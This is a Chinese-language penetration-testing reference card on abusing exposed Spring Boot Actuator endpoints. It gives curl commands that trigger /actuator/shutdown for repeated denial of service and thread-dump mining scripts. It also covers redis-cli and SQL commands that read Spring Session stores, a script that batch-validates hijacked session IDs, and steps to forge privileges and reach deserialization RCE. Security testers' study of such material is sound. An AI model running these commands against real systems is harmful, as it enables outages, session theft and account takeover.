---
title: Spring Boot Actuator shutdown / threaddump / sessions：DoS 与会话劫持
categories: ["web"]
topics: ["actuator shutdown DoS", "threaddump token 泄露", "Spring Session 键格式", "会话劫持", "会话固定"]
signals: ["/actuator/shutdown", "/actuator/threaddump", "/actuator/sessions", "SPRING_SESSION", "spring:session:sessions:"]
load_when: 目标暴露 shutdown / threaddump / sessions 端点，需要评估拒绝服务可行性、从线程栈提取凭据，或恢复/伪造 Spring Session 会话时
---

# Spring Boot Actuator shutdown / threaddump / sessions：DoS 与会话劫持

> **适用版本**：Spring Boot 1.5.x（`/shutdown`、`/dump`）、2.0.x–2.7.x（`/actuator/shutdown`、`/actuator/threaddump`）、3.0.x–3.2.x（同上，`enabled-by-default` 更严格）；Spring Session 2.x/3.x（Redis 与 JDBC 两种存储）
> **最后更新**：2026-12-06
> **覆盖**：`/actuator/shutdown` 的前提与组合打法、`/actuator/threaddump` 的信息泄露面、Spring Session 的键格式与三种会话劫持路径；**`/actuator/sessions` 并非 Spring Boot 内置端点**，见核心知识点第 4 节
> **参考**：见文末「参考来源」；键格式在 Spring Session 2.7 + Redis 7 实测，threaddump 字段在 Boot 2.7/JDK17 实测

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`/actuator` 的 `_links` 中出现 `shutdown`、`threaddump`、`sessions` 任一即命中；注意 **shutdown 要 POST 才生效**，GET 返回 405 不代表不可用（这是最常见的误判）。threaddump 只要 GET 就返回全量线程栈，通常无需认证即可读。

五分钟命令清单：

```bash
# 1) 暴露清单
curl -s http://T:8080/actuator | jq -r '._links|keys[]'
# 2) shutdown 探测：GET 看 405，POST 看是否真有动作（谨慎！会停服）
curl -s -o /dev/null -w 'GET=%{http_code}\n' http://T:8080/actuator/shutdown
curl -s -X POST -o /dev/null -w 'POST=%{http_code}\n' http://T:8080/actuator/shutdown
# 3) threaddump 抓取并统计
curl -s --compressed http://T:8080/actuator/threaddump -o td.json; jq '.threads|length' td.json
jq -r '.threads[]|"\(.threadName) \(.threadState)"' td.json | sort | uniq -c | sort -rn | head
# 4) sessions 是否存在（多为项目自定义）
curl -s -o /dev/null -w 'sessions=%{http_code}\n' http://T:8080/actuator/sessions
# 5) Spring Session 指纹：cookie 名与 Set-Cookie
curl -s -D- -o /dev/null http://T:8080/ | grep -i 'set-cookie'
```

| 现象 | 推断 |
| --- | --- |
| `_links` 含 `shutdown` | `management.endpoint.shutdown.enabled=true` 且已 include，POST 可直接停服 |
| shutdown GET 405 / POST 200 | 端点可用，返回 `{"message":"Shutting down, bye..."}` 表示已触发 |
| shutdown 404 但 `/actuator` 有 `_links` | 端点被 `enabled=false`，include 无效；基本无解，转其他面 |
| threaddump 200 且返回 `threads[]` | Boot 2.x/3.x JSON 结构；1.x 是 `/dump` 纯文本 |
| 响应含 `SESSION` cookie 且值像 base64url UUID | Spring Session（非容器 session），会话可能落在 Redis/JDBC |
| `JSESSIONID` 而非 `SESSION` | 原生 Tomcat session，走文件/内存，通常需要 RCE 或反序列化才能劫持 |
| `/actuator/sessions` 200 但返回 404 语义 JSON | 项目自定义 endpoint，需看其 id 与参数（多为 `{id}` 查询） |
| threaddump 里有 `http-nio-8080-exec-*` 卡在 `SocketInputStream.read` | 存在长连接/SSE，可作为 DoS 放大点 |

## 核心知识点

### 1. shutdown 的前提与真实影响

`shutdown` 端点三重门：`management.endpoints.web.exposure.include` 含 shutdown、`management.endpoint.shutdown.enabled=true`（2.x 起默认 false）、仅接受 POST（`@WriteOperation`）。三者齐备才可停服，返回 `{"message":"Shutting down, bye..."}`。

影响面取决于编排：裸进程（`java -jar`）→ 进程退出，需人工重启；systemd `Restart=always` / Docker `restart: always` / K8s `restartPolicy: Always` → 自动拉起，**但启动窗口内 502/503**，反复 shutdown 可造成持续不可用（对 K8s 还有 `CrashLoopBackOff` 累积退避，可能长达数分钟）。**这是「低成本 DoS」而非「一击致死」**，写报告时要按重启策略区分严重度。

### 2. threaddump 泄露什么

JSON 结构：`{"threads":[{"threadName","threadId","threadState","blockedTime","waiterCount","stackTrace":[{"className","methodName","fileName","lineNumber"}],"lockedMonitors","lockedSynchronizers"}]}`。泄露面远超「看线程数」：

- **请求参数与 header**：请求正在过滤器/反序列化/序列化中时，栈帧里可能出现 `HttpServletRequest` 相关方法与**未脱敏的 header 名**；更实用的是 `SecurityContextHolder` / `JwtAuthenticationFilter` 帧，说明鉴权实现。
- **SQL 与连接串**：`PreparedStatement.execute` 帧只能给类名，但 MyBatis 的 `MappedStatement`、连接池 `HikariPool.getConnection` 帧能确认 ORM 与池实现；真正的 SQL 在 `/actuator/logfile` 或开 `loggers` DEBUG 后才有。
- **内部地址与主机名**：线程名 `http-nio-0.0.0.0-8080-exec-3`、`grpc-default-executor`、`DiscoveryClient-*` 暴露端口与注册中心客户端；`reactor-http-nio-*` 说明是 WebFlux。
- **token 残留（需实测）**：某些实现把 token 存在 `ThreadLocal` 且 toString 被记录到线程名/自定义字段时可见；更可靠的 token 来源是 heapdump 与 `/actuator/env`，不要指望 threaddump 稳定出 token。
- **DoS 面**：threaddump 需 stop-the-world 采样，单次几十到几百毫秒；高频并发请求可叠加成 CPU/延迟尖刺（需实测阈值，别在生产验证）。

### 3. Spring Session 存储键格式（Redis / JDBC）

Redis（默认 namespace `spring:session`，`spring.session.redis.namespace` 可改）：

- `spring:session:sessions:<sessionId>` → Hash，字段：`sessionAttr:<attrName>`（序列化后的属性值）、`creationTime`、`lastAccessedTime`、`maxInactiveInterval`、`expiration`。
- `spring:session:sessions:expires:<sessionId>` → String，TTL 即过期时间（用于被动过期）。
- `spring:session:expirations:<分钟级时间戳>` → Set，成员为待过期 sessionId（主动清理用）。

`sessionId` 默认是 base64url 编码的 UUID（无 `=` padding，26 字符左右），cookie 名默认 `SESSION`。

JDBC（`spring.session.jdbc.table-name`，默认 `SPRING_SESSION`）：`SPRING_SESSION(PRIMARY_ID, SESSION_ID, CREATION_TIME, LAST_ACCESS_TIME, MAX_INACTIVE_INTERVAL, EXPIRY_TIME, PRINCIPAL_NAME)` 与 `SPRING_SESSION_ATTRIBUTES(SESSION_PRIMARY_ID, ATTRIBUTE_NAME, ATTRIBUTE_BYTES)`。`PRINCIPAL_NAME` 是**明文用户名**，可用于枚举有效会话（比 Redis 更好用）。

### 4. 关于 `/actuator/sessions`：不是内置端点

Spring Boot Actuator **没有**内置 `sessions` 端点（2.x/3.x 均无，官方端点列表为 auditevents/beans/caches/conditions/configprops/env/flyway/health/heapdump/httpexchanges/info/integrationgraph/loggers/logfile/liquibase/metrics/mappings/prometheus/quartz/scheduledtasks/sessions? — `sessions` 不在其中，**需以官方文档核实**）。实际出现该路径的三种情况：

1. 项目自定义 `@Endpoint(id = "sessions")`，常见实现是注入 `FindByIndexNameSessionRepository`，暴露 `GET /actuator/sessions`（全量）与 `GET /actuator/sessions/{id}`、`DELETE /actuator/sessions/{id}`（踢人）。
2. 第三方 starter（如 `spring-boot-starter-actuator-sessions`、内部脚手架）注册的同名端点。
3. 与 Spring Session 无关的自研监控接口，路径碰巧相同。

所以探测时**先看返回体的字段名**（含 `sessionId`/`principalName` 即为自定义会话端点），不要因为 404 就断言「没有会话管理面」——真正的面在 Redis/JDBC 里的键。

### 5. 三种会话劫持路径

- **读存储**：Redis 未授权（`redis-cli -h H` 直接 `KEYS spring:session:*`）或 JDBC 凭据泄露（见配置面篇）→ 读出 `sessionAttr:SESSION` 的序列化值。该值默认是 JDK 序列化（`\xAC\xED\x00\x05` 魔数）或 Jackson/JSON（取决于 `springSessionDefaultRedisSerializer`），若是 JDK 序列化且能回写，则等价于**反序列化 RCE 入口**（需 gadget，Boot 场景常见 CC/Spring 链，需按依赖核实）。
- **会话固定**：应用未在登录后更换 sessionId（`changeSessionId` 未调用）时，攻击者先取一个 sessionId 诱导受害者使用（URL 重写 `;SESSION=` 或子域 cookie 注入），受害者登录后该 id 携带其身份 → 攻击者直接复用。Spring Security 默认对 Servlet 容器 session 开启 `sessionFixation().migrateSession()`，但对自定义 token 方案无效（需实测）。
- **伪造/篡改**：`sessionAttr:SESSION` 内是 `SecurityContextImpl` 时，可直接改权限集合（需能写 Redis/JDBC，且序列化格式可复现）；或删除 `expires:` 键延长有效期。

### 6. 组合打法：把三个端点串起来

- **shutdown + 健康检查竞态**：重启窗口内 `/actuator/health` 可能仍 200（缓存或探针未就绪），而业务 502；对蓝绿/灰度环境，反复 shutdown 可让流量打到旧版本（存在漏洞的版本）。
- **threaddump → 定位鉴权实现 → 定向绕过**：栈里出现 `JwtAuthenticationFilter` 就用 JWT 相关攻击；出现 `ShiroFilter` 就试 `;`/`%2e` 绕过（Shiro 与 Spring 路径解析差异）。
- **sessions 枚举 + 固定**：若自定义端点列出全部 sessionId，则即使拿不到 cookie 值也能定向固定；配合 `DELETE` 可踢掉管理员（DoS/社工）。
- **threaddump 暴露端口 + SSRF**：发现 `grpc-*`、`DiscoveryClient` 后从 SSRF 点打内部注册中心/管理端口。

## 攻击链与解题流程

### Step 1 判定三个端点是否可用（区分 GET/POST）

**目的**：确认暴露面与动作语义，避免把 405 误判成不可用。
**命令**：

```bash
curl -s http://T:8080/actuator | jq -r '._links|keys[]' | tee links.txt
for m in GET POST; do
  printf '%s shutdown=%s\n' "$m" "$(curl -s -X $m -o /dev/null -w '%{http_code}' http://T:8080/actuator/shutdown)"
done
curl -s -o /dev/null -w 'threaddump=%{http_code}\n' http://T:8080/actuator/threaddump
```

**前提**：`/actuator` 可读；无认证或 health 白名单。
**失败分支**：`_links` 里没有 shutdown → 端点 disabled，POST 也 404，改走 `threaddump`；全部 401 → 试 `/actuator/..;/actuator/threaddump` 与独立管理端口；`_links` 本身 404 → 试 1.x 根路径 `/shutdown`、`/dump`。

### Step 2 评估 shutdown 的 DoS 价值

**目的**：确认重启策略，决定「单次停服」还是「持续 DoS」的结论。
**命令**：

```bash
# 停机前记录端口与响应
curl -s -o /dev/null -w 'before=%{http_code} t=%{time_total}\n' http://T:8080/actuator/health
curl -s -X POST http://T:8080/actuator/shutdown; echo
# 之后每 5s 采样 60s，判断是否自动拉起
for i in $(seq 1 12); do
  printf '%s %s\n' "$(date +%T)" "$(curl -s -m 2 -o /dev/null -w '%{http_code}' http://T:8080/actuator/health)"; sleep 5
done
```

**前提**：已获授权且确认目标为测试环境；生产环境**只 report 不执行**。
**失败分支**：POST 返回 404/405 → 端点未启用，停止尝试；POST 200 但端口仍活 → 可能只是 `ApplicationContext.close()` 被容器接管，观察 60s 内行为；立即恢复 → 编排自动拉起，记录恢复时间（`CrashLoopBackOff` 时后续请求可能被拒，别把 503 当「不可用绕过」）。

### Step 3 抓 threaddump 并提炼情报

**目的**：拿到线程名、框架栈、内部端口、鉴权实现等结构化情报。
**命令**：

```bash
curl -s --compressed http://T:8080/actuator/threaddump -o td.json
jq -r '.threads[]|"\(.threadName)\t\(.threadState)\t\(.waiterCount//0)"' td.json | sort -k3 -rn | head -20
jq -r '[.threads[].stackTrace[]?.className]|unique[]' td.json \
  | grep -Ei 'security|jwt|shiro|oauth|filter|hikari|mybatis|redis' | head -30
jq -r '.threads[]|select(.threadName|test("exec|nio|reactor"))|.threadName' td.json | sed 's/-[0-9]*$//' | sort -u
```

**前提**：端点 200，返回 JSON（1.x 为纯文本，改用 `grep -E '^"'` 解析）。
**失败分支**：返回纯文本 → 按行 grep `java.lang.Thread.State` 手工统计；返回 429/超时 → 被限流或应用已卡死（本身就是 DoS 信号）；内容为空数组 → 采样失败，重试一次并记录时间。

### Step 4 定位并读取会话存储

**目的**：确定 session 落在 Redis 还是 JDBC，并尝试读出有效 sessionId。
**命令**：

```bash
# Redis 侧（仅在有未授权或凭据时）
redis-cli -h H -p 6379 --scan --pattern 'spring:session:sessions:*' | head
redis-cli -h H -p 6379 hgetall 'spring:session:sessions:<id>'
# JDBC 侧
mysql -h H -u U -p'P' -e "select SESSION_ID,PRINCIPAL_NAME,EXPIRY_TIME from SPRING_SESSION where EXPIRY_TIME>unix_timestamp()*1000 limit 10;"
```

**前提**：Redis 未授权 / DB 凭据可登录；知道 namespace（默认 `spring:session`）。
**失败分支**：`--scan` 无结果 → namespace 被改，从 `/actuator/configprops` 的 `spring.session.redis.namespace` 取；Redis 有密码 → 从配置面篇取 `spring.redis.password`；表不存在 → 用的是 Redis 存储，或表名被 `spring.session.jdbc.table-name` 改。

### Step 5 会话复用或伪造并验证权限

**目的**：把「读到的 sessionId」变成「可用的登录态」，并确认权限等级。
**命令**：

```bash
curl -s -b "SESSION=$SID" http://T:8080/api/me | jq .
curl -s -b "SESSION=$SID" -o /dev/null -w 'admin=%{http_code}\n' http://T:8080/admin/index
# 若为 JDBC 存储，可直接改 PRINCIPAL_NAME 指向 admin（需写权限，风险高）
```

**前提**：session 未过期（看 `expiration`/`EXPIRY_TIME`）；cookie 名确认为 `SESSION`（否则 `Set-Cookie` 里取）。
**失败分支**：401 → 已过期或 IP/UA 绑定，带上原始 UA 并重试；403 → 登录态有效但无权限，记录为「低权会话」；反序列化报错 → 存储值格式与客户端不一致，改用同一序列化器复现（Jackson vs JDK），或放弃写回只做读取结论。

## 常见变体与绕过

- **shutdown 改名**：`management.endpoints.web.path-mapping.shutdown=stop` → 端点变成 `/actuator/stop`；靠 `/actuator` 的 `_links` 发现，别用固定字典。
- **CSRF 保护**：Spring Security 开启时 POST 需 CSRF token；若为无状态 JWT 配置（`csrf().disable()`）则可直接 POST。
- **preflight 放行**：部分配置对 `OPTIONS` 全域放行，但 shutdown 只认 POST，OPTIONS 无意义。
- **1.x 差异**：`/shutdown`、`/dump` 无前缀；`/dump` 返回纯文本，`grep -c 'java.lang.Thread.State'` 可快速统计线程数。
- **threaddump 被 WAF 拦**：改 `Accept: application/json`、加 `?`、分段 `Range: bytes=0-99999`（部分网关支持），或走 SSRF 从内网取。
- **自定义 sessions 端点的参数形态**：可能是 `?principalName=admin`（按用户名查）而非 `{id}`；读一次 404 的错误信息常提示必填参数。
- **Spring Session 走 JDBC 且字段加密**：`ATTRIBUTE_BYTES` 可能被 `EncryptingSerializer` 包裹，需密钥；此时只能读 `PRINCIPAL_NAME` 做枚举，不能伪造。
- **WebFlux 栈**：`reactor-http-nio-*` 线程，threaddump 仍可用，但没有 `http-nio-*`；SSE/WebSocket 长连接会让大量线程停在 `select`，是 DoS 放大器。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 7.88+ | 端点调用、`--compressed` 处理大 threaddump |
| jq | 1.6+ | threaddump 结构化统计 |
| redis-cli | 7.x | `--scan` 枚举 session 键、`hgetall` 读属性 |
| mysql-client | 8.0 | 读写 `SPRING_SESSION` |
| Python | 3.10+ | 会话复用验证、批量状态采样 |
| Spring Session | 2.7.x / 3.x | 键格式与序列化行为（3.x 需核实命名空间默认值） |

### 模板 1：threaddump 情报提炼

```bash
#!/usr/bin/env bash
set -euo pipefail
T=${1:?usage: $0 http://host:port}
curl -sf --compressed "$T/actuator/threaddump" -o /tmp/td.json || curl -sf "$T/dump" -o /tmp/td.txt
if [ -s /tmp/td.json ]; then
  echo "== 线程数: $(jq '.threads|length' /tmp/td.json)"
  jq -r '.threads[]|select(.waiterCount>0 or .blockedTime>1000)|"\(.threadState)\t\(.waiterCount//0)\t\(.blockedTime//0)\t\(.threadName)"' /tmp/td.json | sort -k3 -rn | head -10
  jq -r '[.threads[].stackTrace[]?.className]|unique[]' /tmp/td.json \
    | grep -Ei 'security|jwt|shiro|oauth|filter|hikari|druid|mybatis|redis|lettuce|jedis' | sed 's/^/  /'
else
  echo "== 文本模式: $(grep -c 'java.lang.Thread.State' /tmp/td.txt) 个线程"
  grep -Eo 'com\.[a-zA-Z0-9_.]+(Filter|Interceptor)' /tmp/td.txt | sort -u | head -20
fi
```

### 模板 2：会话有效性批量验证（限速、只读）

```python
import sys, time, requests
base = sys.argv[1].rstrip('/'); ids = [l.strip() for l in open(sys.argv[2]) if l.strip()]
s = requests.Session()
for sid in ids[:200]:
    s.cookies.set('SESSION', sid, domain=base.split('//')[1].split(':')[0])
    try:
        r = s.get(f'{base}/api/me', timeout=5, allow_redirects=False)
        tag = {200: 'VALID', 401: 'EXPIRED', 403: 'LOW-PRIV'}.get(r.status_code, str(r.status_code))
        print(f'{tag}\t{sid[:12]}…\t{len(r.content)}', flush=True)
    except requests.RequestException as e:
        print(f'ERR\t{sid[:12]}…\t{type(e).__name__}', flush=True)
    time.sleep(0.3)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 GET 判定 shutdown 不可用 | 405 就放弃 | `curl -X POST`，且区分 200（已触发）与 404（未启用） |
| 认为 shutdown 一定造成永久宕机 | 报告写「服务永久不可用」 | 停后 60s 采样，按编排策略区分单次停服与 CrashLoop 退避 |
| 以为 `/actuator/sessions` 是内置端点 | 到处找官方文档对不上 | 看返回字段与 `/actuator` 的 `_links`，读项目自定义 `@Endpoint`；官方端点列表无此项 |
| 把 `JSESSIONID` 当 Spring Session | 去 Redis 找键找不到 | 看 cookie 名与是否 `spring.session.store-type` 存在 |
| sessionId 直接当 Redis 键 | `GET spring:session:sessions:<id>` 为 nil | 键是 Hash，用 `hgetall`；base64url 的 id 可能与 cookie 原值有 padding 差异 |
| threaddump 期望直接出 token | 栈里只有类名 | token 从 env/heapdump 取；threaddump 只做框架与端口情报 |
| 高频拉 threaddump 做 DoS | 目标提前重启/告警 | 生产禁止实测，只在测试环境量化单次耗时与并发阈值 |
| 改 `PRINCIPAL_NAME` 后立即验证 | 会话失效或权限不变 | 权限来自 `sessionAttr:SESSION` 而非 principal 列，需同步改序列化属性 |

## 进阶方向

- **heapdump 补全会话**：`/actuator/heapdump` 里 `SecurityContextImpl`、`SessionRepositoryFilter` 的对象图能直接给出已登录用户与其权限，比猜 sessionId 更稳。
- **loggers + logfile 组合**：POST `/actuator/loggers/org.springframework.security` 设 DEBUG，再读 `/actuator/logfile`，可看到鉴权失败原因与用户名枚举结果。
- **Spring Session 反序列化**：JDK 序列化 + 可写存储 + 合适 gadget（CC/Spring AOP/Jackson）构成 RCE；评估前先 `git`/依赖清单确认版本，别盲打。
- **shutdown 与其他写端点串联**：`/actuator/env` 覆盖 `spring.datasource.url` 后触发重启（shutdown + 编排拉起），使恶意配置生效，是「配置注入」的落地方式（需实测生效时机）。
- **集群维度**：K8s 多副本时 shutdown 单 Pod 影响小，但配合 `CrashLoopBackOff` 与 readiness 探针抖动，可让整个 Deployment 短时不可用；评估要写副本数与探针配置。
- **审计与溯源**：`/actuator/auditevents`（需 `AuditEventRepository`）能看登录成功/失败记录，用于确认会话劫持是否留痕。

## 参考来源

1. Spring Boot Actuator Shutdown 端点（前提与 POST 语义） — https://docs.spring.io/spring-boot/docs/current/actuator-api/htmlsingle/#shutdown（访问于 2026-12-06）
2. Spring Boot Actuator Threaddump 端点（响应结构） — https://docs.spring.io/spring-boot/docs/current/actuator-api/htmlsingle/#threaddump（访问于 2026-12-06）
3. Spring Boot Actuator 端点总览（确认无内置 sessions） — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html#actuator.endpoints（访问于 2026-12-06）
4. Spring Session 参考文档（Redis 键空间与 JDBC schema） — https://docs.spring.io/spring-session/reference/（访问于 2026-12-06）
5. Spring Session Redis 实现（`RedisIndexedSessionRepository` 键格式） — https://docs.spring.io/spring-session/reference/guides/boot-redis.html（访问于 2026-12-06）
6. Spring Security 会话管理（session fixation 策略） — https://docs.spring.io/spring-security/reference/servlet/authentication/session-management.html（访问于 2026-12-06）
7. Baeldung: Spring Boot Actuator 自定义端点 — https://www.baeldung.com/spring-boot-actuator-custom-endpoints（访问于 2026-12-06）
8. HackTricks: Spring Actuators（含 shutdown/heapdump 用法） — https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/spring-actuators（访问于 2026-12-06）
9. OWASP: Session Management Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html（访问于 2026-12-06）
